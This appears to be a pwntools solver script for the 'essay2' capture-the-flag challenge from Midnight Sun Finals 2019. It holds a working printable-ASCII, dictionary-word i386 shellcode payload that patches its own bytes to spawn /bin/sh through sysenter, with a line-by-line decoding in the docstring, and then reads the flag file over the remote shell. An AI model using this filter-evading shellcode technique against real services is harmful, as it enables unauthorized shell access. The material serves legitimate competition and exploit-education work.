#!/usr/bin/env python3
"""CI solver for essay2 (Midnight Sun Finals 2019).

The service spell-checks the input word by word, insists every byte is
printable ASCII, then executes the line as i386 code from an RWX page
(eax = edx = page base, so al = dl = 0; ecx = input length).

Every byte of the essay is executed, delimiters included, and every word
has to be dictionary English preceded by a space (one punctuation may sit
between). The letters give inc/dec/push/pop, `h` (push imm32), `j` (push
imm8) and `a` (popa); the separators give the rest:

  "x y"   space = `and [reg+off], r8`   (x = modrm, y = disp8 = patch target)
  "x, y"  comma = `sub al, 0x20`        (y executes from its first letter)
  "x 5 y" digit = `xor eax, imm32`      (the next 4 bytes are the immediate)

So the text is self-modifying: a handful of `and`s clear bits in bytes that
are executed later.

    COPY AB AD, hood X al ape, GO, 5, O Q ai AE, GONE, GONE, GONE,
    j j j BIN ADO al, Q, TUTU, a cohere 42494 ?4 ?bin?sh

  COPY            ecx = page (push eax / pop ecx)
  AB AD           al is still 0: zero the two imm8 bytes at 0x42/0x44
  , hood X        push "ood " / pop eax: al = ah = 0x6f
  al ape          and [ecx+0x6c], ah / [ecx+0x70], ah: '?' -> '/'
  , GO            al = 0x4f
  , 5, O Q        al = 0x2f, then xor eax, ", O ": al = 0x03, ah = 0x4f
  ai              and [ecx+0x69], ah: '?' -> 0x0f (sysenter)
  AE              and [ecx+0x45], al: 'B' -> 0x02 (add r8, r/m8)
  , GONE x3       padding, harmless
  j j j           push 0x20 (future eax), push 0, push 0 (patched above)
  BIN             add cl, [ecx+0x4e]: ecx += 'l' = 0x6c -> "/bin/sh"
  ADO al          harmless
  , Q             push ecx (the path pointer)
  , TUTU          four junk pushes (popa reads 8 dwords)
  , a             popa: ebx = path, ecx = edx = 0, eax = 0x20
  cohere 42494    'h' swallows the following space with its immediate; the
                  last '4' swallows the next one: al = 0x20^0x32^0x39^0x20
                  = 11 (execve)
  ?4              patched to 0f 34: sysenter
  ?bin?sh         the path (patched to /bin/sh; the page is zero beyond it)

No 0xcd 0x80 can be made by clearing bits, hence sysenter.
"""
import sys
import time

from pwn import remote

ESSAY = (
    b"COPY AB AD, hood X al ape, GO, 5, O Q ai AE, GONE, GONE, GONE, "
    b"j j j BIN ADO al, Q, TUTU, a cohere 42494 ?4 ?bin?sh"
)

# Offsets the self-patches rely on.
WANT = {
    0x42: b" ", 0x44: b" ",  # push imm8 bytes that become argv = envp = NULL
    0x45: b"B",  # add opcode, from 'B' & 0x03
    0x4E: b"l",  # 'l' = 0x6c: where "/bin/sh" will be
    0x69: b"?", 0x6A: b"4",  # sysenter
    0x6C: b"?", 0x70: b"?",  # the two slashes of the path
}
for off, char in WANT.items():
    assert ESSAY[off : off + 1] == char, (hex(off), ESSAY[off : off + 1])
assert len(ESSAY) == 0x73
assert all(0x20 <= b <= 0x7F for b in ESSAY) and b"\n" not in ESSAY

# The service reads the whole line with getline before anything executes, and
# cin buffers whatever else arrived in the meantime. Give the shell time to
# start before talking to it.
SETTLE = 3


def main() -> None:
    host, port = sys.argv[1], int(sys.argv[2])
    io = remote(host, port)
    io.sendline(ESSAY)
    time.sleep(SETTLE)
    io.sendline(b"cat /home/ctf/flag.txt; echo")
    sys.stdout.write(io.recvall(timeout=20).decode("latin1"))


if __name__ == "__main__":
    main()
